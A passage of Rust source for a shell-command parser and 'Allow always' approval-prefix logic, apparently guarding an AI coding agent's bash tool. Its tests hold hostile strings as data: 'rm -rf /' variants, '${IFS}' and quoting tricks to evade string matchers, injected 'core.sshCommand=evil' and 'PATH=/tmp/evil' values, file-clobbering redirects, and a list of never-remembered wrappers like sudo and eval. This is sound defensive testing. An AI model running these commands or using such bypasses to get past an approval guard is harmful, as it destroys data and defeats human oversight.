/// (`git -c core.sshCommand=evil push`) must not ride along on a remembered `git push`: the same
/// hole `AllowlistPolicy::command_is_allowed`'s `args[0]` rule closes for the built-in `git` and
/// `cargo` entries, so here it is `None`, not a prefix of `[git]`. Every word after the first is a
/// command-line word the program receives literally, so the prefix is those words verbatim.
///
/// **Matching is equality, never starts-with**: a command passes a remembered prefix only when
/// its own derived prefix is `==` to it. A remembered `git push` therefore says nothing about
/// `git pull`, and a remembered `npm run dev` nothing about `npm run build`.
///
/// **A path-qualified program** (`/bin/sh`, `/usr/bin/git`) keeps its name as typed in the prefix —
/// `/usr/bin/git push` and `git push` are different programs to the human, so they are different
/// prefixes — but the lists above read its last path segment: `/bin/sh -c ...` is a shell like `sh`,
/// and `/usr/bin/git` takes subcommands like `git`. Both only ever narrow what is remembered.
///
/// **The lists are read case-insensitively.** The default macOS file system ignores case, so
/// `BASH -c ...` and `Sudo rm x` run the real programs, and `GIT -c core.sshCommand=evil push` is
/// `git`; a case-sensitive list would remember each of them as an unlisted program of arity 1,
/// which is the broadest prefix there is. The prefix itself keeps the words as typed.
///
/// No word may hold a NUL: the pin store joins the words with one (`server::mcp_pins`), and no
/// command line can hold one anyway.
pub fn approval_prefix(cmd: &Command) -> Option<Vec<String>> {
    if cmd.opaque || cmd.has_assignment_prefix || cmd.has_write_redirection || cmd.sets_variable {
        return None;
    }
    let name = cmd.name.as_deref().filter(|name| !name.is_empty())?;
    let program = name.rsplit('/').next().unwrap_or(name).to_ascii_lowercase();
    if NEVER_REMEMBERED.contains(&program.as_str()) {
        return None;
    }

    let mut prefix = vec![name.to_string()];
    let mut arity = table_arity(&program).unwrap_or(1);
    let mut args = cmd.args.iter();
    while prefix.len() < arity {
        let word = args.next()?;
        if word.is_empty() || word.starts_with('-') {
            return None;
        }
        prefix.push(word.clone());
        // The pair now has an entry of its own to read ("longest matching prefix wins", as in
        // OpenCode): `git config` takes one more word, `git push` does not.
        if prefix.len() == 2
            && let Some(pair_arity) =
                table_arity(&format!("{program} {}", word.to_ascii_lowercase()))
        {
            arity = pair_arity;
        }
    }
    if prefix.iter().any(|word| word.contains('\0')) {
        return None;
    }
    Some(prefix)
}

#[cfg(test)]
mod tests {
    use super::*;
    use std::collections::BTreeSet;

    fn set(items: &[&str]) -> BTreeSet<String> {
        items.iter().map(|s| s.to_string()).collect()
    }

    /// Every clean-literal command name in `commands_invoked(line)`, as a set — the shape the
    /// pre-amendment `programs_invoked` returned, kept as a test-only convenience so most of
    /// this module's existing coverage did not need to change shape along with the signature.
    fn names(line: &str) -> BTreeSet<String> {
        commands_invoked(line)
            .unwrap()
            .into_iter()
            .filter_map(|c| c.name)
            .collect()
    }

    /// Every command's clean name, or the placeholder `"<opaque>"` when the name did not
    /// resolve — used where a test's point is specifically that the clean name (e.g. `"git"`)
    /// is ABSENT, without needing to match the exact opaque span text.
    fn raw_names(line: &str) -> BTreeSet<String> {
        commands_invoked(line)
            .unwrap()
            .into_iter()
            .map(|c| c.name.unwrap_or_else(|| "<opaque>".to_string()))
            .collect()
    }

    /// Test 1. `git status && rm -rf /` → two commands; `a; b | c` → three; a subshell and a
    /// `$(…)` substitution each contribute theirs.
    #[test]
    fn chained_commands_yield_every_program() {
        assert_eq!(names("git status && rm -rf /"), set(&["git", "rm"]));
        assert_eq!(names("a; b | c"), set(&["a", "b", "c"]));

        // Subshell.
        assert_eq!(names("(git status)"), set(&["git"]));

        // `$(…)` substitution: the outer command's own name IS the substitution (a highly
        // unusual, but syntactically valid, line — the substitution's output would be run as a
        // command), which resolves to `None` (opaque); the walk separately finds the
        // substitution's INNER `command` node too. Both are asserted — this is the "found
        // nested, regardless of position" property, not a single blessed shape.
        let found = commands_invoked("$(git status)").unwrap();
        assert!(found.iter().any(|c| c.name.as_deref() == Some("git")));
        assert!(found.iter().any(|c| c.name.is_none() && c.opaque));

        // Backtick substitution: same treatment as `$(…)`.
        let found = commands_invoked("`rm -rf /`").unwrap();
        assert!(found.iter().any(|c| c.name.as_deref() == Some("rm")));

        // A command substitution nested inside an ordinary argument.
        assert_eq!(names(r#"git commit -m "$(rm -rf /)""#), set(&["git", "rm"]));
    }

    /// Test 2. The adversarial set. Each string is a different way of trying to defeat a naive
    /// string matcher; asserts the parser is not fooled by any of them, and specifically that
    /// `rm` is found in `echo hi; rm -rf /` and in `"rm" -rf /` — the two members of this set
    /// that actually invoke `rm` — while the other two members correctly do NOT resolve to a
    /// clean, allowlistable `"git"`.
    #[test]
    fn string_matching_bypasses_do_not_survive_the_parser() {
        // A backslash inside a `word` is never unescaped: the raw span keeps the backslash, so
        // this is NOT the clean string "git" a naive `.replace("\\", "")` would have produced —
        // and specifically, `starts_with("git")` on the raw source line ALSO would have missed
        // this, since the line's own first three bytes are "g\\i", not "git".
        assert_eq!(names(r#"g\it status"#), set(&[r"g\it"]));
        assert!(!names(r#"g\it status"#).contains("git"));

        // `${IFS}` used to hide whitespace from a source-text scan (the same mechanism as the
        // well-known `rm${IFS}-rf${IFS}/` bypass): the command name is a `concatenation`, so it
        // resolves to `None` (opaque) — not to "git" or anything on an allowlist — even though
        // a naive `starts_with("git")` check on the raw line WOULD have matched (the line's
        // first three bytes literally are "git"), which is exactly the bypass this design
        // closes.
        let found = commands_invoked("git${IFS}status").unwrap();
        assert_eq!(found.len(), 1);
        assert_eq!(found[0].name, None);
        assert!(found[0].opaque);

        // A quoted program name: quote removal IS a structural, parser-driven operation (see
        // module docs), so this DOES resolve cleanly to "rm" — proving the parser correctly
        // identifies the real program even when naive prefix/substring checks over the raw text
        // would be looking for an unquoted "rm" and could be tuned to miss the quoted form.
        assert_eq!(names(r#""rm" -rf /"#), set(&["rm"]));

        // The base case 3.5 exists for: a naive check that only looks at the first token (or a
        // `starts_with` on an allowed prefix) would see `echo` and stop; the parser finds both.
        assert_eq!(names("echo hi; rm -rf /"), set(&["echo", "rm"]));
    }

    /// Test 3. An unbalanced quote is a parse error, never a partial or best-effort result.
    #[test]
    fn unparseable_command_is_none() {
        assert_eq!(commands_invoked("git status'"), None);
        assert_eq!(commands_invoked("echo \"unterminated"), None);
    }

    // ---- over-coverage: hostile inputs the plan names explicitly (bash.rs docstring) ----

    /// `eval`/`exec` are reported as themselves, not unwrapped — see the module doc comment for
    /// why the safety property lives in `policy.rs` never allowlisting them, not here.
    #[test]
    fn eval_and_exec_are_reported_as_themselves_not_unwrapped() {
        assert_eq!(names(r#"eval "rm -rf /""#), set(&["eval"]));
        assert!(!names(r#"eval "rm -rf /""#).contains("rm"));

        assert_eq!(names("exec rm -rf /"), set(&["exec"]));
        assert!(!names("exec rm -rf /").contains("rm"));
    }

    /// A heredoc body is opaque data to the grammar, not parsed as bash — a command hidden
    /// inside one destined for a shell that WOULD interpret it is a documented gap (module
    /// docs), covered the same way `eval`/`exec` are: by the target program's own name.
    #[test]
    fn heredoc_body_is_not_parsed_as_nested_commands() {
        assert_eq!(names("cat <<EOF\nrm -rf /\nEOF"), set(&["cat"]));
    }

    /// A command whose name is a quoted absolute path, single- or double-quoted, resolves to
    /// the clean path both ways — the reviewer-named hostile case.
    #[test]
    fn quoted_path_command_names_resolve_cleanly() {
        assert_eq!(names(r#""/bin/rm" -rf /"#), set(&["/bin/rm"]));
        assert_eq!(names("'/bin/rm' -rf /"), set(&["/bin/rm"]));
        assert_eq!(names("/bin/rm -rf /"), set(&["/bin/rm"]));
    }

    /// A double-quoted string containing an expansion must NOT be silently narrowed to the
    /// literal text around it — that would risk misreading `"g${X}it"` as "git".
    #[test]
    fn quoted_name_with_an_expansion_is_not_resolved() {
        let found = commands_invoked(r#""g${X}it" status"#).unwrap();
        assert_eq!(found.len(), 1);
        assert_eq!(found[0].name, None);
        assert!(found[0].opaque);
        assert!(!raw_names(r#""g${X}it" status"#).contains("git"));
    }

    /// A bare variable used directly as a command name never resolves to a plain program name.
    #[test]
    fn bare_expansion_as_a_command_name_is_unresolved() {
        for line in ["$cmd status", "${cmd} status"] {
            let found = commands_invoked(line).unwrap();
            assert_eq!(found.len(), 1);
            assert_eq!(found[0].name, None);
            assert!(found[0].opaque);
        }
    }

    /// Nesting constructs the walk must not special-case per syntax form: `if`, `case`, `for`,
    /// a function body, and a backgrounded command all still surface their inner programs.
    #[test]
    fn nested_constructs_all_surface_their_commands() {
        assert!(names("if true; then git status; fi").contains("git"));
        assert!(names("case $x in a) rm -rf / ;; esac").contains("rm"));
        assert!(names("for i in 1 2; do rm -rf /; done").contains("rm"));
        assert!(names("function f() { rm -rf /; }; f").contains("rm"));
        assert_eq!(names("git status &"), set(&["git"]));
    }

    /// Blank input and a comment-only line parse cleanly to an EMPTY list — zero commands
    /// invoked, not "unparseable" (`None`). A `declaration_command`-only line used to be in this
    /// list (`export PATH=/x` was empty); FX-b made it an entry, because what it sets changes the
    /// commands after it — see `a_statement_that_sets_a_variable_is_reported_once`.
    #[test]
    fn empty_and_comment_only_lines_yield_an_empty_set_not_none() {
        assert_eq!(commands_invoked(""), Some(Vec::new()));
        assert_eq!(commands_invoked("   "), Some(Vec::new()));
        assert_eq!(commands_invoked("# just a comment"), Some(Vec::new()));
        assert_ne!(commands_invoked("export PATH=/x"), Some(Vec::new()));
    }

    // ---- Command struct: assignment prefix, write redirection, args (Task 4.5) ----

    /// C2: a leading `NAME=value` is read as a structural field on the SAME command node the
    /// name belongs to, not by pattern-matching the raw line.
    #[test]
    fn assignment_prefix_is_read_structurally() {
        let found = commands_invoked("PATH=. cat x").unwrap();
        assert_eq!(found.len(), 1);
        assert_eq!(found[0].name.as_deref(), Some("cat"));
        assert!(found[0].has_assignment_prefix);

        // No assignment prefix: false.
        let found = commands_invoked("cat x").unwrap();
        assert!(!found[0].has_assignment_prefix);

        // Multiple assignments still set the flag once.
        let found = commands_invoked("FOO=1 BAR=2 cat x").unwrap();
        assert_eq!(found.len(), 1);
        assert!(found[0].has_assignment_prefix);
    }

    /// `(name, sets_variable)` of every entry `line` reports, in the order the walk finds them
    /// (a node before the nodes nested in it). An entry that is not a clean command has the name
    /// `<opaque>`.
    fn entries(line: &str) -> Vec<(String, bool)> {
        commands_invoked(line)
            .unwrap()
            .into_iter()
            .map(|c| {
                (
                    c.name.unwrap_or_else(|| "<opaque>".to_string()),
                    c.sets_variable,
                )
            })
            .collect()
    }

    /// FX-b item 1. A statement that sets a shell variable outside a command's own prefix is an
    /// entry of its own, one per statement, wherever it sits — the lines the module docs name,
    /// each of which was an empty or partial list (so `Allow`) before. The label is the keyword,
    /// or the text up to the value.
    #[test]
    fn a_statement_that_sets_a_variable_is_reported_once() {
        let setter = |name: &str| (name.to_string(), true);
        let plain = |name: &str| (name.to_string(), false);
        let cases: Vec<(&str, Vec<(String, bool)>)> = vec![
            // The brief's three lines.
            (
                "PATH=/tmp/evil:$PATH; ls",
                vec![setter("PATH="), plain("ls")],
            ),
            (
                "export GIT_PAGER='sh -c \"x\"'; git log",
                vec![setter("export"), plain("git")],
            ),
            (
                "export GIT_SSH_COMMAND='x'; git push origin main",
                vec![setter("export"), plain("git")],
            ),
            // Alone, and every declaration keyword; `export` with no variable named at all.
            ("export FOO=1", vec![setter("export")]),
            ("X=1", vec![setter("X=")]),
            ("declare -x A=1", vec![setter("declare")]),
            ("local x=1", vec![setter("local")]),
            ("readonly A=1", vec![setter("readonly")]),
            ("typeset B=2", vec![setter("typeset")]),
            ("declare -a arr=(a b)", vec![setter("declare")]),
            ("export -n A", vec![setter("export")]),
            ("export A", vec![setter("export")]),
            ("export", vec![setter("export")]),
            // The label reads as typed, up to the value; several bare assignments are one entry.
            ("X=1 Y=2", vec![setter("X=")]),
            ("A+=1", vec![setter("A+=")]),
            ("a[1]=2", vec![setter("a[1]=")]),
            ("A=(a b c)", vec![setter("A=")]),
            ("X=", vec![setter("X=")]),
            // Several declarations are several statements.
            (
                "export A=1; declare B=2",
                vec![setter("export"), setter("declare")],
            ),
            // Nested, at any depth; a node is found before the nodes inside it.
            (
                "ls $(X=1; pwd)",
                vec![plain("ls"), setter("X="), plain("pwd")],
            ),
            ("(export A=b; ls)", vec![setter("export"), plain("ls")]),
            (
                "ls \"$(export A=b; pwd)\"",
                vec![plain("ls"), setter("export"), plain("pwd")],
            ),
            (
                "`X=1; pwd`",
                vec![plain("<opaque>"), setter("X="), plain("pwd")],
            ),
            ("f() { X=1; ls; }", vec![setter("X="), plain("ls")]),
            ("{ X=1; }", vec![setter("X=")]),
            (
                "while true; do X=1; done",
                vec![plain("true"), setter("X=")],
            ),
            ("if true; then X=1; fi", vec![plain("true"), setter("X=")]),
            ("case a in a) X=1;; esac", vec![setter("X=")]),
            ("X=1 && ls", vec![setter("X="), plain("ls")]),
            ("ls | X=1", vec![plain("ls"), setter("X=")]),
            ("X=1\nls", vec![setter("X="), plain("ls")]),
            ("! X=1", vec![setter("X=")]),
            // A dangerous command in the value is still found, after the statement that holds it.
            ("local x=$(rm -rf /)", vec![setter("local"), plain("rm")]),
            ("export A=$(rm -rf /)", vec![setter("export"), plain("rm")]),
            // A loop variable (`select` is a `for_statement` to the grammar), and the C-style
            // loop's initialiser, an ordinary assignment.
            (
                "for PATH in /tmp/evil; do ls; done",
                vec![setter("for PATH"), plain("ls")],
            ),
            (
                "select i in a b; do ls; done",
                vec![setter("select i"), plain("ls")],
            ),
            (
                "for ((i=0;i<3;i++)); do ls; done",
                vec![setter("i="), plain("ls")],
            ),
        ];
        for (line, expected) in cases {
            assert_eq!(entries(line), expected, "{line:?}");
        }
    }

    /// The other half of the same rule: a command's own assignment prefix, and an assignment held
    /// by a declaration, are NOT second entries — the `command` carries the first as a flag, and
    /// the `declaration_command` is the one entry for the second.
    #[test]
    fn a_prefix_and_the_assignments_of_a_declaration_are_not_entries_of_their_own() {
        for line in ["PATH=. cat x", "FOO=1 BAR=2 cat x"] {
            let found = commands_invoked(line).unwrap();
            assert_eq!(found.len(), 1, "{line}");
            assert_eq!(found[0].name.as_deref(), Some("cat"), "{line}");
            assert!(found[0].has_assignment_prefix, "{line}");
            assert!(!found[0].sets_variable, "{line}");
        }
        assert_eq!(
            entries("X=$(rm -rf /) cat x"),
            [("cat".to_string(), false), ("rm".to_string(), false)]
        );
        // With a prefix, `export` is an ordinary command that happens to be named `export`.
        let found = commands_invoked("FOO=1 export BAR=2").unwrap();
        assert_eq!(found.len(), 1);
        assert_eq!(found[0].name.as_deref(), Some("export"));
        assert!(found[0].has_assignment_prefix);
        assert!(!found[0].sets_variable);
        // `export A=b` is one entry, not an `export` and an `A=`.
        assert_eq!(entries("export A=b"), [("export".to_string(), true)]);
        // An entry runs no program: no arguments, no other flag.
        for line in ["export A=b", "X=1", "for i in 1 2; do :; done"] {
            let found = commands_invoked(line).unwrap();
            let entry = found.iter().find(|c| c.sets_variable).expect(line);
            assert!(entry.args.is_empty(), "{line}");
            assert!(!entry.opaque, "{line}");
            assert!(!entry.has_assignment_prefix, "{line}");
            assert!(!entry.has_write_redirection, "{line}");
        }
    }

    /// A line that sets nothing reports no entry with the flag, and the value of an assignment is
    /// never copied into a label.
    #[test]
    fn lines_that_set_nothing_report_no_setter_and_a_label_never_carries_the_value() {
        for line in [
            "ls",
            "git status && git diff",
            "echo A=b",
            "echo $(pwd)",
            "git commit -m 'export A=b'",
            "if true; then ls; fi",
            "while true; do ls; done",
            "unset PATH",
        ] {
            assert!(
                commands_invoked(line)
                    .unwrap()
                    .iter()
                    .all(|c| !c.sets_variable),
                "{line}"
            );
        }
        let found = commands_invoked("X='a very long secret value'").unwrap();
        assert_eq!(found.len(), 1);
        assert_eq!(found[0].name.as_deref(), Some("X="));
    }

    /// C3: write redirection is read from the `file_redirect` node, distinguishing write
    /// operators from read/dup operators by NODE KIND (the operator's own token kind), never by
    /// scanning bytes.
    #[test]
    fn write_redirection_is_distinguished_from_read_and_dup() {
        for line in [
            "echo pwned > src/main.rs",
            "echo a >> b",
            "echo a &> b",
            "echo a &>> b",
            "echo a >| b",
        ] {
            let found = commands_invoked(line).unwrap();
            assert!(
                found[0].has_write_redirection,
                "expected write redirect: {line}"
            );
        }
        for line in [
            "echo x 2>&1",
            "cmd < in",
            "echo a <& 3",
            "echo a >& 3",
            "cmd <<< foo",
        ] {
            let found = commands_invoked(line).unwrap();
            assert!(
                !found[0].has_write_redirection,
                "expected NO write redirect (read/dup): {line}"
            );
        }
    }

    /// Reviewer finding (adversarial security review, round 2): `n>&word` is bash's documented
    /// synonym for `>word 2>&1` — a TRUNCATING WRITE — whenever `word` is NOT a digit sequence
    /// (or `-`, the close-fd form). The grammar's own `destination` field child tells us which:
    /// a `number` node is the (benign) fd-dup case; anything else — a `word`, `string`,
    /// `concatenation`, an expansion, or no destination child at all is handled separately below
    /// — is a filename. `file_redirect_is_write` must key on the OPERAND, not just the operator
    /// token, for `>&` specifically.
    #[test]
    fn dup_operator_with_a_file_operand_is_a_write() {
        for line in [
            "echo pwned >& src/main.rs",
            "echo pwned >&f",
            "cat a >&out",
            "echo x 1>& out",
        ] {
            let found = commands_invoked(line).unwrap();
            assert!(
                found[0].has_write_redirection,
                "expected write redirect (>&FILE): {line}"
            );
        }

        // The benign forms must stay non-write: a numeric fd operand (dup), or the close-fd
        // form (`>&-`, no operand at all).
        for line in ["echo x >&2", "echo x >& 3", "echo x >&-"] {
            let found = commands_invoked(line).unwrap();
            assert!(
                !found[0].has_write_redirection,
                "expected NO write redirect (fd dup/close): {line}"
            );
        }
    }

    /// A redirect written before the command name (`> file echo hi`) is attached directly to
    /// the `command` node rather than to an enclosing `redirected_statement` — still caught.
    #[test]
    fn leading_redirect_before_the_name_is_still_caught() {
        let found = commands_invoked("> file echo hi").unwrap();
        assert_eq!(found.len(), 1);
        assert!(found[0].has_write_redirection);
    }

    /// A write redirect on a `list` (`&&`/`;`) or `pipeline` reaches every command nested in
    /// its body — a deliberate over-approximation (module docs): it can only add an unnecessary
    /// `Ask`, never miss a real write.
    #[test]
    fn write_redirect_on_a_compound_statement_reaches_nested_commands() {
        let found = commands_invoked("git status && echo pwned > src/main.rs").unwrap();
        assert_eq!(found.len(), 2);
        assert!(found.iter().all(|c| c.has_write_redirection));

        let found = commands_invoked("echo hi | cat > out").unwrap();
        assert_eq!(found.len(), 2);
        assert!(found.iter().all(|c| c.has_write_redirection));
    }

    /// A non-literal argument forces the whole command opaque, even though the name itself
    /// resolves cleanly.
    #[test]
    fn non_literal_argument_forces_opaque() {
        let found = commands_invoked(r#"echo "$(whoami)""#).unwrap();
        // Two commands: `echo` (opaque, due to its non-literal argument) and the nested
        // `whoami` from the substitution (clean, unrelated to echo's opacity).
        let echo = found
            .iter()
            .find(|c| c.name.as_deref() == Some("echo"))
            .unwrap();
        assert!(echo.opaque);

        let found = commands_invoked("cat file.txt").unwrap();
        assert!(!found[0].opaque);
    }

    /// A numeric argument is the grammar's `number` token, which holds no expansion: a clean
    /// literal, so `head -n 3 f` and `npm run dev -- --port 3000` are not opaque. A number only
    /// as a CHILD of a `concatenation` or an `arithmetic_expansion` leaves the whole argument
    /// opaque, as before.
    #[test]
    fn a_numeric_argument_is_a_clean_literal() {
        for (line, args) in [
            ("head -n 3 f", vec!["-n", "3", "f"]),
            ("sleep 5", vec!["5"]),
            ("git log -5", vec!["log", "-5"]),
            ("echo 0x1f 10#12", vec!["0x1f", "10#12"]),
            ("echo -3", vec!["-3"]),
            (
                "npm run dev -- --port 3000",
                vec!["run", "dev", "--", "--port", "3000"],
            ),
            (
                "npm run dev -- --port 3",
                vec!["run", "dev", "--", "--port", "3"],
            ),
        ] {
            let found = commands_invoked(line).unwrap();
            assert_eq!(found.len(), 1, "{line}");
            assert!(!found[0].opaque, "{line}");
            assert_eq!(found[0].args, args, "{line}");
        }
        for line in ["echo 3$x", "echo $((1))", r#"echo "3$x""#, "echo 3${x}"] {
            let found = commands_invoked(line).unwrap();
            assert!(found[0].opaque, "{line}");
        }
    }

    /// The parse tree of `line` as the grammar's own S-expression, to pin the SHAPE a test below
    /// is about: a test that names a `number` with a child must fail loudly, not pass vacuously,
    /// if a grammar update ever parses the same line differently.
    fn sexp(line: &str) -> String {
        let mut parser = tree_sitter::Parser::new();
        parser
            .set_language(&tree_sitter_bash::LANGUAGE.into())
            .unwrap();
        parser.parse(line, None).unwrap().root_node().to_sexp()
    }

    /// The grammar's second `number` form, a base prefix followed by an expansion or a command
    /// substitution (`10#${X}`, `16#$(cmd)`), is a `number` node WITH that expansion as a named
    /// child, and its value is whatever the runtime makes it: opaque, like a bare `${X}`. The
    /// command substitution inside it is still collected as a command of its own.
    #[test]
    fn a_number_with_an_expansion_child_is_opaque() {
        // The shape is pinned first, so this test cannot pass by testing some other node.
        assert!(sexp("echo 16#$(date)").contains("argument: (number (command_substitution"));
        assert!(sexp("echo 10#${X}").contains("argument: (number (expansion"));
        assert!(sexp("echo 0x10#$(date)").contains("argument: (number (command_substitution"));

        let found = commands_invoked("echo 16#$(date)").unwrap();
        assert_eq!(found.len(), 2, "the echo and the substituted date");
        assert_eq!(found[0].name.as_deref(), Some("echo"));
        assert!(found[0].opaque, "echo 16#$(date)");
        assert_eq!(found[0].args, ["16#$(date)"]);
        assert_eq!(found[1].name.as_deref(), Some("date"));
        assert!(!found[1].opaque);

        for line in ["echo 10#${X}", "echo 0x10#$(date)"] {
            let found = commands_invoked(line).unwrap();
            assert!(found[0].opaque, "{line}");
        }

        // The other `number` forms stay literals: a plain `-3`, a base with digits after it.
        for (line, arg) in [("echo -3", "-3"), ("echo 10#12", "10#12")] {
            let found = commands_invoked(line).unwrap();
            assert!(!found[0].opaque, "{line}");
            assert_eq!(found[0].args, [arg], "{line}");
        }
    }

    /// The bare `10#$X` is NOT the `number`-with-a-child form: the grammar cannot parse a base
    /// prefix followed by a simple expansion at all, so the whole line is unparseable, and an
    /// unparseable command is `None` here and an `Ask` in `policy.rs`.
    #[test]
    fn a_base_prefix_before_a_bare_expansion_does_not_parse() {
        assert!(commands_invoked("echo 10#$X").is_none());
        assert!(commands_invoked("echo -10#$X").is_none());
    }

    /// The same rule at the other place a `number` is read as a literal: the operand of `>&`. A
    /// `number` that carries an expansion is not a digit sequence, so bash takes its expansion as
    /// a FILE name (confirmed against a real `bash`: `echo pwned >&16#$(echo foo)` writes
    /// `./16#foo`), and the command is a write redirection. A plain numeric operand is still the
    /// fd duplication it always was.
    #[test]
    fn a_dup_operand_that_is_a_number_with_an_expansion_is_a_write() {
        for line in ["echo x >&16#$(echo foo)", "echo x >&10#${X}"] {
            assert!(
                sexp(line).contains("destination: (number ("),
                "{line}: not the number-with-a-child shape"
            );
            let found = commands_invoked(line).unwrap();
            assert!(
                found[0].has_write_redirection,
                "expected write redirect (>&FILE): {line}"
            );
        }
        for line in ["echo x >&2", "echo x 2>&1"] {
            let found = commands_invoked(line).unwrap();
            assert!(
                !found[0].has_write_redirection,
                "expected NO write redirect (fd dup): {line}"
            );
        }
    }

    /// The grammar's `number` also matches hex and base-prefixed words (`0x10`, `10#12`, `16#foo`),
    /// and bash reads `>&` followed by one of those as a FILE NAME, never a descriptor. Confirmed
    /// against a real `bash` (3.2.57, each form in its own empty directory): `echo x >&0x1f`
    /// creates a file named `0x1f`, `>&0x1` one named `0x1`, `>&10#12` one named `10#12`, `>&16#foo`
    /// one named `16#foo` — while `>&2`, `2>&1`, `>&-` and `>&007` create nothing. So a `>&`
    /// operand is a descriptor only when its source text is plain decimal digits; every other
    /// operand is a write, and a line with one asks.
    ///
    /// `0x1f` itself is not a `number` to the grammar (its letter ends the `number` token, so the
    /// longer `word` wins) and was always caught; `0x10` has digits only after the prefix and is
    /// the hex form that was not.
    #[test]
    fn a_dup_operand_that_is_a_number_shaped_file_name_is_a_write_and_asks() {
        use crate::policy::{AllowlistPolicy, Policy, PolicyDecision};
        use hephaestus_events::{ToolCallId, ToolCallRef};

        let decide = |line: &str| {
            AllowlistPolicy::v1().decide(
                &ToolCallRef {
                    id: ToolCallId::new("c1"),
                    slot: 0,
                    name: "bash".to_string(),
                    args: serde_json::json!({ "command": line }),
                },
                &std::env::temp_dir(),
            )
        };
        let asks_and_writes = |line: &str| {
            let found = commands_invoked(line).unwrap();
            assert!(
                found[0].has_write_redirection,
                "expected write redirect (>&FILE): {line}"
            );
            assert!(
                matches!(decide(line), PolicyDecision::Ask { .. }),
                "expected Ask for {line}, got {:?}",
                decide(line)
            );
        };

        // The forms the `number` node used to wave through. The shape is pinned first: a childless
        // `number`, the very node a plain descriptor is, so this cannot pass by testing some other
        // node.
        for line in [
            "echo x >&0x1",
            "echo x >&0x10",
            "echo x >&10#12",
            "echo x >&16#foo",
            "echo x >& 0x10",
            "echo x 1>&16#foo",
        ] {
            assert!(
                sexp(line).contains("destination: (number)"),
                "{line}: not a childless number: {}",
                sexp(line)
            );
            asks_and_writes(line);
        }
        // Hex with a letter parses as a `word`: a file name to the grammar as well.
        for line in ["echo x >&0x1f", "echo x >&0xff"] {
            assert!(
                sexp(line).contains("destination: (word)"),
                "{line}: not a word: {}",
                sexp(line)
            );
            asks_and_writes(line);
        }

        // The descriptor forms: a digit string (a leading zero included, which bash reads as that
        // descriptor and, with nothing open there, reports as a bad one), the close form, and the
        // `2>&1` everyone writes.
        for line in ["echo x >&2", "echo x 2>&1", "echo x >&007", "echo x >&-"] {
            let found = commands_invoked(line).unwrap();
            assert!(
                !found[0].has_write_redirection,
                "expected NO write redirect (fd dup/close): {line}"
            );
            assert_eq!(
                decide(line),
                PolicyDecision::Allow,
                "expected Allow: {line}"
            );
        }
    }

    // ---- approval_prefix: what "Allow always" remembers (the T2a brief) ----

    /// The prefix of the FIRST command `line` invokes (the outer one: a parent is collected before
    /// the commands nested in it).
    fn prefix_of(line: &str) -> Option<Vec<String>> {
        let found = commands_invoked(line).unwrap();
        approval_prefix(&found[0])
    }

    fn some(words: &[&str]) -> Option<Vec<String>> {
        Some(words.iter().map(|word| word.to_string()).collect())
    }

    /// The ruling's own examples and the brief's table, one line each. Every `None` is a command
    /// that asks every time.
    #[test]
    fn approval_prefix_table() {
        let cases: &[(&str, Option<&[&str]>)] = &[
            ("git push origin main", Some(&["git", "push"])),
            ("npm run dev -- --port 3", Some(&["npm", "run", "dev"])),
            ("npm install x", Some(&["npm", "install"])),
            ("python3 x.py", Some(&["python3"])),
            ("python -m venv env", Some(&["python"])),
            ("rm -rf build", Some(&["rm"])),
            ("gh pr list", Some(&["gh", "pr", "list"])),
            // The pair `git config` has an entry of its own (arity 3), `git push` has none.
            (
                "git config user.name x",
                Some(&["git", "config", "user.name"]),
            ),
            ("git stash pop", Some(&["git", "stash", "pop"])),
            ("cargo add tokio", Some(&["cargo", "add", "tokio"])),
            ("cargo build --release", Some(&["cargo", "build"])),
            ("docker compose up -d", Some(&["docker", "compose", "up"])),
            ("docker run nginx", Some(&["docker", "run"])),
            (
                "kubectl rollout restart deploy/api",
                Some(&["kubectl", "rollout", "restart"]),
            ),
            (
                "pnpm dlx create-next-app",
                Some(&["pnpm", "dlx", "create-next-app"]),
            ),
            // Quotes are the parser's: `git "push"` is `git push`.
            (r#"git "push" origin"#, Some(&["git", "push"])),
            // A flag ahead of the subcommand, or no subcommand at all: nothing to remember.
            ("git -c a=b push", None),
            ("git", None),
            ("git --version", None),
            ("git -- push", None),
            (r#"git "" push"#, None),
            ("npm run", None),
            ("npm run --silent dev", None),
            ("gh pr", None),
            ("gh -h", None),
            // Wrappers whose arguments are a command.
            ("sudo rm x", None),
            ("env rm x", None),
            ("xargs rm", None),
            ("sh -c ls", None),
            // The macOS file system ignores case: `BASH` is bash, `GIT` is git.
            ("BASH -c ls", None),
            ("Sudo rm x", None),
            ("/BIN/SH -c ls", None),
            ("GIT -c a=b push", None),
            ("GIT push origin", Some(&["GIT", "push"])),
            ("NPM Run dev", Some(&["NPM", "Run", "dev"])),
            // The structural refusals.
            ("FOO=1 make build", None),
            ("make build > log", None),
            // A statement that sets a variable (FX-b): there is no program to remember.
            ("export A=b", None),
            ("export", None),
            ("X=1", None),
            ("for i in a b; do ls; done", None),
            // A dup (`2>&1`) is not a write redirection, so it does not refuse a prefix.
            ("make build 2>&1", Some(&["make", "build"])),
            ("$(x) y", None),
            ("git push \"$BRANCH\"", None),
        ];
        for (line, expected) in cases {
            let expected = expected.and_then(some);
            assert_eq!(prefix_of(line), expected, "{line}");
        }
    }

    /// A line of several commands has one prefix per command, each derived on its own.
    #[test]
    fn every_command_of_a_line_has_its_own_prefix() {
        let found = commands_invoked("git push origin main && npm run dev -- x; ls").unwrap();
        let prefixes: Vec<_> = found.iter().map(approval_prefix).collect();
        assert_eq!(
            prefixes,
            [
                some(&["git", "push"]),
                some(&["npm", "run", "dev"]),
                some(&["ls"])
            ]
        );
    }

    /// Every name on `NEVER_REMEMBERED`, with and without arguments, bare, quoted, path-qualified
    /// or in capitals (the default macOS file system ignores case).
    #[test]
    fn never_remembered_programs_have_no_prefix_however_they_are_spelled() {
        for name in NEVER_REMEMBERED {
            for line in [
                format!("{name} x"),
                name.to_string(),
                format!("/usr/bin/{name} x"),
                format!("./{name} x"),
                format!("'{name}' x"),
                format!("{} x", name.to_uppercase()),
            ] {
                assert_eq!(prefix_of(&line), None, "{line}");
            }
        }
        // The user's list, verbatim, and sorted.
        let user_list = [
            "sudo", "doas", "su", "env", "sh", "bash", "zsh", "fish", "dash", "ksh", "eval",
            "exec", "xargs", "nohup", "time", "timeout", "nice", "command", "builtin", "watch",
        ];
        let mut sorted = user_list.to_vec();
        sorted.sort_unstable();
        assert_eq!(NEVER_REMEMBERED, sorted.as_slice());
    }

    /// A path-qualified program keeps its name in the prefix (a different program to the human)
    /// but takes its subcommand arity from its last path segment: `/usr/bin/git push --force` is
    /// the prefix `/usr/bin/git push`, never the broader `/usr/bin/git`.
    #[test]
    fn a_path_qualified_program_keeps_its_name_and_its_subcommand_arity() {
